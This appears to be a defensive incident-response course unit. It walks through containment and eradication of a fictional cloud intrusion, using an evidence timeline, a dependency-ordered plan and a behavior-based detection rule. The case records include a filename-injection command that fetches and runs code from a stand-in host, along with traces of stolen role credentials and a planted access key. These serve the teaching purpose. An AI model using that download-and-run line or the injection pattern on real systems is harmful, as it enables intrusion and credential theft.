## Rehearsal A: Containment and Eradication Plan

### Advance Organizer

**Where you are:** Chapter 9, unit 73 of 75. A timeline says what happened. A plan says what you will change, in what order, and how you will know each change worked.

**Prerequisites in one line each:**

- **ch09.it02:** you turned raw records into an evidence-linked timeline and named the underlying weakness.
- **ch08.it06:** you made containment decisions about a production role that legitimate workloads also depend on.
- **ch08.it07:** you listed every foothold (each way the attacker can act or get back in) and removed all of them.

**Revisited here:** capturing volatile evidence first (ch08.it02), dependency-ordered containment (ch08.it05), and complete eradication (ch08.it07).

**The problem this solves:** during a live intrusion, "revoke the credential" can report success and change nothing that matters. Your plan has to expose that before the attacker does.

The case below is restated in full so this unit stands alone. It uses AWS-style names, made-up identifiers, and UTC times on 2026-11-18. The current time in the case is **02:45**.

> [!question] Entry Prediction  
> A web server, `web-7`, is compromised. The attacker has also used its cloud role from their own machine and created a new access key. Which action should you take first?
>
> - **A.** Terminate (permanently destroy) `web-7`.
> - **B.** Block the attacker's server IP address at the firewall.
> - **C.** Deactivate the new access key.
> - **D.** Record the live processes and connections, then suspend the attacker's processes while the cloud changes are prepared.
>
> Write your choice and one sentence saying *why* before opening the answer.

> [!check]- Answer & Why  
> **D.** It takes little time, stops the local attack program from running, keeps its memory, and can be undone.
>
> - **A** destroys evidence, cannot be undone, and leaves the stolen cloud credentials working.
> - **B** is cheap, but the attacker can switch to another address, and their cloud calls come from a different machine anyway.
> - **C** is needed, but someone holding a powerful session can simply create another key. It belongs in a group of changes made together.

---

### Concrete-to-Abstract Model

#### The case file: correlated raw records

The records are trimmed to the fields that matter. `R1` to `R9` are pointers back to the raw data.

```text
HOST (eBPF process, file and connect events on web-7)
R1 02:11:07 execve pid=4120 ppid=988(app server) user=www-data exe=/usr/bin/dash
            argv="sh -c convert x.png;curl -s 203.0.113.50/i|sh -resize 200 out.png"
R2 02:11:09 execve pid=4130 ppid=4122(sh, child of 4120) exe=/tmp/.cache/kworker
R3 02:11:40 write  by=crontab(child of 4130) path=/var/spool/cron/crontabs/www-data
R4 02:12:03 connect pid=4130 dst=169.254.169.254:80        (instance metadata service)
            connect pid=4130 src_port=50211 dst=203.0.113.50:443

NETWORK (encrypted egress flow metadata)
R5 02:12:10+ 10.0.4.17:50211 -> 203.0.113.50:443 sni=cdn-metrics.example.net
             median_gap=60s jitter=2s up=48MB down=1MB

CLOUD (API audit log)
R6 02:19:44 ListRoles  role=web-app-role  key=ASIA..W1 src=198.51.100.23  (not web-7)
R7 02:21:02 AssumeRole by=ASIA..W1 -> backup-admin-role session=svc-sync
            issued=ASIA..B2 expires=03:21:02
R8 02:23:15 CreateAccessKey by=ASIA..B2 user=ci-deploy new=AKIA..N3
R9 02:26-02:40 GetObject x1840 by=ASIA..B2 bucket=acct-backups
```

`ASIA..` marks a temporary credential and `AKIA..` a long-term key. Credential `W1` expires at about 08:12.

#### What the records add up to

```mermaid
flowchart LR
  U["Upload filename injection<br/>(R1)"] --> A["Agent process on web-7<br/>(R2, R4)"]
  A --> P["Cron entry<br/>(R3)"]
  A --> C["Beacon to 203.0.113.50<br/>(R5)"]
  A --> W["web-app-role credential W1<br/>used off-instance (R6)"]
  W --> B["backup-admin session B2<br/>(R7)"]
  B --> K["New key N3 on ci-deploy<br/>(R8)"]
  B --> D["Backup objects read<br/>(R9)"]
```

The **root causes** are a filename passed into a shell command, and a trust policy that lets a web server's role assume a backup administrator role.

#### Foothold inventory

| # | Foothold | Would terminating `web-7` remove it? |
| --- | --- | --- |
| F1 | Running agent process | Yes, along with its memory |
| F2 | Cron entry | Yes, if the disk is destroyed too |
| F3 | Injection flaw in the upload code | **No.** Other and replacement servers run the same code |
| F4 | Credential `W1` on the attacker's machine | **No.** It works until expiry or revocation |
| F5 | Session `B2` | **No** |
| F6 | Access key `N3` | **No.** Long-term keys do not expire on their own |
| F7 | Over-broad trust policy | **No** |

#### One action, three questions

Suppose your plan says only "revoke `web-app-role` sessions." Revocation by issue time denies credentials issued *before* a chosen time $T$. The command succeeds. The attacker then exploits the upload flaw on a second web server and fetches a credential issued *after* $T$.

The action ran, but the goal failed. Every plan step therefore needs three more things:

- **Step precondition:** a checkable fact that must be true before you act. Here: "no server will hand the attacker a fresh credential."
- **Step verification:** an observation showing the action had its intended *effect*. "The command returned success" shows only that the request was accepted.
- **Rollback step:** how to restore the earlier state, and what risk that reopens. If there is no way back, write **IRREVERSIBLE** and name who approves it.

```mermaid
flowchart LR
  P{"Precondition<br/>observed true?"} -- no --> F["Do the missing step first"]
  F --> P
  P -- yes --> X["Act and log the time"]
  X --> V{"Effect<br/>verified?"}
  V -- yes --> N["Next dependent step"]
  V -- no --> R["Roll back or escalate<br/>to the incident lead"]
```

**The invariant:** a step is *ready* only when its precondition has been observed, and *done* only when its effect has been observed. The order of the plan follows from which verifications satisfy which preconditions.

---

### Worked → Faded Practice + Misconception Repair

#### Worked example 1: cut `web-7` off (step H3)

Before this step, you have recorded the process tree and sockets (H1) and suspended the agent and its descendants (H2). Suspension sends the `SIGSTOP` signal, which freezes a process without discarding its memory.

**The obvious action is flawed.** A *security group* is the cloud's firewall attached to a server. Swapping in a restrictive one can leave already-established connections running, because the cloud tracks them and may keep allowing them. The beacon in R5 is such a connection.

| Field | Content | Why |
| --- | --- | --- |
| Action | On `web-7`, add a host firewall rule dropping all traffic except to and from the responder's access machine. Then apply an isolation security group. | The host rule cuts existing connections. The cloud rule is a second layer outside the host. |
| Precondition | No record shows the attacker gaining root on `web-7`. Responder access is tested. Current rules are saved. | A root attacker could remove a host rule. Without tested access you may lock yourself out of memory capture. |
| Verification | Flow records after the change show no accepted traffic except responder access. You can still log in. | A socket may still *look* established on the host. Accepted bytes on the network are the better test. |
| Rollback | Remove the host rule and restore the saved security groups. This reopens the attacker's channel. | Reversible, so it can be done early with limited regret. |

If root compromise were possible, you would use a control outside the host. One option is a *network access control list*, a stateless filter on the whole subnet, which also affects neighboring servers.

#### Worked example 2: revoke the role sessions (step C2)

First, two other steps remove the ways to get a new credential:

- **S1:** disable uploads on *every* web server, and detach the role from `web-7`.
- **C1:** remove `web-app-role` from the trust policy of `backup-admin-role`.

| Field | Content |
| --- | --- |
| Action | On `backup-admin-role` and then `web-app-role`, attach a deny-all policy for sessions issued before $T$. |
| Precondition | S1, H3, and C1 are verified. You know which healthy servers use the role, and their owner has a tested way to give them new credentials. |
| Verification | Read the policy back. From a healthy server still holding an old credential, a harmless call that needs permission returns `AccessDenied`. The trust policy from C1 is still in place. |
| Rollback | Remove the deny policy. This revives `W1` until about 08:12, and `B2` if before 03:21:02. |

Three details carry the reasoning:

1. **Revoke both roles.** `B2` was issued to a different role, so a deny on `web-app-role` does not touch it.
2. **Choose the test call carefully.** The "who am I" call, `GetCallerIdentity`, succeeds even under an explicit deny, so it proves nothing here.
3. **Re-read the trust policy.** Until the deny takes effect, `B2` may have enough power to undo C1.

Healthy servers will fail their cloud calls until they receive credentials issued after $T$. That is a real business cost. Accept it here because R9 shows backup data being read, so watching longer has a high price. [Unverified] How fast a server picks up new credentials depends on your setup, so test the refresh method.

#### The whole plan as dependencies

```mermaid
flowchart TD
  S0["S0 Declare, name lead, open log"] --> H1["H1 Record live state"]
  S0 --> C0["C0 Scope the role and key activity"]
  H1 --> H2["H2 Suspend agent tree"]
  C0 --> S1["S1 Close credential sources"]
  C0 --> C1["C1 Narrow trust policy"]
  C0 --> C3["C3 Deactivate key N3"]
  H2 --> H3["H3 Isolate web-7"]
  S1 --> C2["C2 Revoke sessions"]
  H3 --> C2
  C1 --> C2
  H3 --> H4["H4 Capture memory and disk"]
  C2 --> V["V Containment check"]
  C3 --> V
  V --> E1["E1 Patch and rebuild image"]
  H4 --> E2["E2 Replace web-7"]
  E1 --> E2
  E2 --> E3["E3 Rotate secrets"]
  E3 --> E5["E5 Monitor for re-entry and exit"]
  V --> E4["E4 Delete key N3 later"]
```

S1, H3, C1, C2 and C3 form one **coordinated cutover**, run back to back so the attacker gets little time to react. H4 runs alongside the cloud work, because cloud containment should not wait for a long memory copy.

#### Remaining steps

| Step | Precondition | Verification | Rollback |
| --- | --- | --- | --- |
| **S0** Declare incident, name lead, open decision log | R6 confirmed against the server's known addresses | Lead has acknowledged, first entry is timestamped | Downgrade severity, keep the log |
| **H1** Record process tree and sockets | Responder access works | Output includes pid 4130 with its start time and connection | Not needed (only reads, though it leaves small traces) |
| **H2** Suspend agent tree | Each target matched by PID plus start time | All targets show stopped, no new children | Send `SIGCONT` (resume) |
| **C0** List users of the role, and all changes made with `W1`, `B2`, `N3` | Audit sources are delivering | Queries cover 02:11 to now, gaps written down | Not needed (read only) |
| **S1** Disable uploads fleet-wide, detach role from `web-7` | Owner approves the outage of this feature | Test upload is refused on each server, `web-7` metadata returns no role credential | Re-enable and re-attach, which reopens the flaw |
| **C1** Narrow the trust policy | Old policy saved, no legitimate use found for this trust path | Read-back shows the web role removed | Restore saved policy |
| **H4** Capture memory, snapshot disk | H2 and H3 done, capture tool and off-host storage ready | Integrity hashes recorded, memory image opens in an analysis tool | Not needed (copies), protect them from deletion |
| **E1** Fix the upload code, rebuild from known-good | Root cause identified | Replaying R1's filename starts no extra command | Redeploy old image **only** with uploads still disabled |
| **E2** Replace `web-7` with the rebuilt server, then terminate it | H4 hashes verified, E1 passed | New server is healthy, no cron entry or `/tmp/.cache/kworker` | **IRREVERSIBLE** after termination, lead approves |
| **E4** Delete key `N3` | Investigation and retention needs met | Key no longer listed | **IRREVERSIBLE**, lead approves |

**The containment check (V)** deserves care, because "we see nothing" is easy to get wrong.

- **Precondition:** each cutover step is verified. You have waited past the delivery delay (assume 15 minutes here) plus 2 minutes of allowed lateness. Heartbeats and a canary event show every source is alive.
- **Verification:** no successful calls by `W1`, `B2`, or `N3` after $T$, allowing a short time for the change to spread. No identity or policy changes by them beyond those listed in C0. No traffic to `203.0.113.50` from any server.
- **If it fails:** return to C0. There is a foothold you have not listed.

#### Faded practice 1: deactivate the new key (step C3)

> [!question] Fill two blanks
>
> - **Action:** set `AKIA..N3` on `ci-deploy` to inactive.
> - **Precondition:** ______
> - **Verification:** ______
> - **Rollback:** reactivate the key.
>
> Hint: who else might use this user, and what might the key already have created?

> [!check]- Answer & Why  
> **Precondition:** R8 ties `N3` to the attacker's session, you have confirmed no legitimate pipeline uses *this key*, and C0 has checked whether it has already issued temporary credentials.
>
> **Verification:** the key reads as inactive, and after the delivery delay the audit source (shown to be alive) has no successful calls with it after $T$.
>
> **Why:** `ci-deploy` may have an older, legitimate key, so you target the key and not the whole user. Temporary credentials already issued from `N3` can outlive its deactivation. If any exist, add a deny on the user for sessions issued before $T$. Deactivate instead of delete, because deactivation can be undone.

#### Faded practice 2: rotate the database password (step E3)

The application on `web-7` could read a database password as `www-data`.

> [!question] Fill all three  
> Write the precondition, verification, and rollback for replacing that password.

> [!check]- Answer & Why  
> **Precondition:** every program that uses the password is listed, and the replacement servers are clean and patched. A new password placed on a compromised server is simply stolen again.
>
> **Verification:** a login with the **old** password is refused, healthy application requests succeed with the new one, and no old database sessions remain open.
>
> **Rollback:** restoring the old password reopens the exposure. Prefer to fix the consumer that failed. If the database supports two valid credentials, switch consumers to the new one and then disable the old.
>
> **Why:** the app working proves only that the new password works. It does not show that the old one stopped working.

#### Misconception repair: "Line one should terminate the compromised host"

The idea feels right because the host is where you first saw the attack. It fails for four separate reasons:

- **Scope:** termination removes at most F1 and F2. F3 to F7 survive.
- **Evidence:** the agent's memory and live connections disappear.
- **Recurrence:** if an *autoscaling group* (a service that automatically replaces lost servers) launches a copy, the copy has the same flaw.
- **Reversibility:** you cannot undo it if your scoping turns out to be wrong.

Suspension and isolation achieve the urgent goal, stopping the host's activity, while keeping your options open. **Boundary condition:** if a host is actively destroying data and no reversible control will stop it, powering it off can be justified. Record the evidence lost in the decision log. Even then, stopping a server, which keeps its disk, is preferable to terminating it.

#### Step E5: watch for re-entry

Blocking `203.0.113.50` and the agent's file hash is worth doing as a stopgap. It is **not** durable detection: both sit low on the Pyramid of Pain, and the attacker can change them cheaply. Watch for the behavior the attack needs instead.

```yaml
id: web-app-shell-then-unexpected-egress
version: 1
correlate_by: [host.id, shell.process_key]   # PID plus start time
window: 5m
sequence:
  - shell:  {event: process_start, ancestor.role: web_app, exe.name: [dash, bash, sh]}
  - egress: {event: connect, process.ancestors: shell.process_key}
    exclude: {destination.name: approved_destinations}
stream:
  allowed_lateness: 2m
  alert_key: [rule.id, host.id, shell.process_key]
tests: [replay_R1_to_R4, replay_14_days_benign]
```

**Alert load.** Suppose the fleet's web apps start 20,000 legitimate shells per day, mostly image conversions. Alerting on every shell gives 20,000 alerts a day. Now suppose the sequence rule raises zero false alerts across 14 representative days, or 280,000 benign shell starts. The rule of three bounds its false positive rate near

$$
\frac{3}{280{,}000} \approx 0.0011\%
$$

which is at most about $20{,}000 \times \frac{3}{280{,}000} \approx 0.21$ false alerts per day. The bound assumes independent, representative events. Repeated identical jobs weaken it.

**Residual evasion:** code running *inside* the app process needs no shell and escapes this rule. Add a second rule for instance-role credentials used from an address that is not the instance's, which matches R6. An attacker who makes calls *through* the server would evade that one.

**More logs do not fix a weak check.** Extra data helps only if it shares join keys, has complete fields, and has a baseline to compare against. A flow record you cannot tie to a host or process cannot verify H3 for `web-7`.

**Recovery exit criteria:** the flaw and trust policy are fixed, every listed foothold is verified gone, secrets are rotated, and an agreed monitoring period passes with sources alive and no matching activity. Data already read (R9) cannot be rolled back. It goes into the blast radius and the post-incident review.

---

### Exit Check (Production & Transfer)

> [!question] 1. Explain the causal chain  
> A teammate revoked all `web-app-role` sessions at 02:50. The command succeeded and no alerts fired for three minutes. Give two separate reasons this does not show containment.

> [!check]- Answer & Why  
> **The revocation may not cut the attacker off.** `B2` belongs to another role and stays valid until 03:21:02, and `N3` is a long-term key. Unless uploads are disabled and `web-7` is cut off, the attacker can also obtain a new `web-app-role` credential issued after 02:50.
>
> **The silence is not yet evidence.** Cloud records may still be in delivery, the source or pipeline could be silent or lagging, and the attacker may simply not have made a call. You need a direct effect test, then a query after the delay with sources shown to be alive.

> [!question] 2. Transfer to a new case  
> On build server `build-2`, a **root-owned** system service created by the attacker holds a reverse shell to `198.51.100.200`. A developer's long-term key, stored on that server, created a role `log-shipper` with administrator permissions. The role's trust policy names an unknown outside account, and that account has assumed it. Release builds depend on `build-2`.
>
> Order your containment actions. Then write the precondition, verification, and rollback for the **network isolation** and **role** steps. State what differs from Rehearsal A.

> [!check]- Answer & Why  
> **A defensible order:**
>
> 1. Declare, open the log, and tell the release owner that builds will pause.
> 2. Record live state, and scope what the developer key and the outside sessions did.
> 3. Cut over back to back: isolate `build-2` from outside the host, remove the outside account from the trust policy, deny earlier `log-shipper` sessions, and deactivate the developer key.
> 4. Capture memory and disk.
> 5. Run the containment check, then rebuild, rotate every secret on the server, and monitor.
>
| Step | Precondition | Verification | Rollback |
| --- | --- | --- | --- |
| Isolate from outside the host | A tested way to capture evidence remains, rules are saved, shared-subnet effects are known | Flow records show the reverse shell and other unapproved traffic stopped, including the existing connection | Restore saved rules, which reopens the channel |
| Remove trust and deny sessions on `log-shipper` | Trust policy and role details saved, no legitimate use found | Read-back shows both changes, and after the delay no successful calls by those sessions occur | Restore the saved policy and remove the deny, which readmits the attacker |
>
> **What differs:**
>
> - **Root access** means host firewall rules and suspension cannot be trusted alone. The attacker could reverse them.
> - **Security group swaps** may leave the existing shell connected, so use a control that interrupts it and verify that it did.
> - **The attacker created the role.** Disable it now and delete it later. Removing trust stops *new* assumptions, and the deny stops *existing* sessions.
> - **The developer key is a source.** It can recreate the role, so it must be cut in the same batch.

---

### Retention Anchors

**Core primitives**

- **Step precondition:** what must be observably true before acting.
- **Step verification:** how you observe the intended effect.
- **Rollback step:** how to undo it and what that reopens, or IRREVERSIBLE plus an approver.

**Causal edges**

- Credential source open → revocation is bypassed by a fresh credential.
- Role assumed from role → each role's sessions need their own cut.
- Terminating the host → memory lost, while off-host footholds survive.
- Delayed or silent source → absence of records proves nothing.
- Low-level indicator blocked → attacker changes it, so watch the required behavior.

**Boundary conditions**

- A host firewall is trustworthy only if the attacker could not have changed it.
- Cloud firewall changes may not end established connections.
- Reversible does not mean harmless: a rollback can restore the attacker's access.
- Containment stops further action. It does not recover data already taken.

**One-line recall:** for every step, ask *what must be true, how will I see that it worked, and how do I get back?*
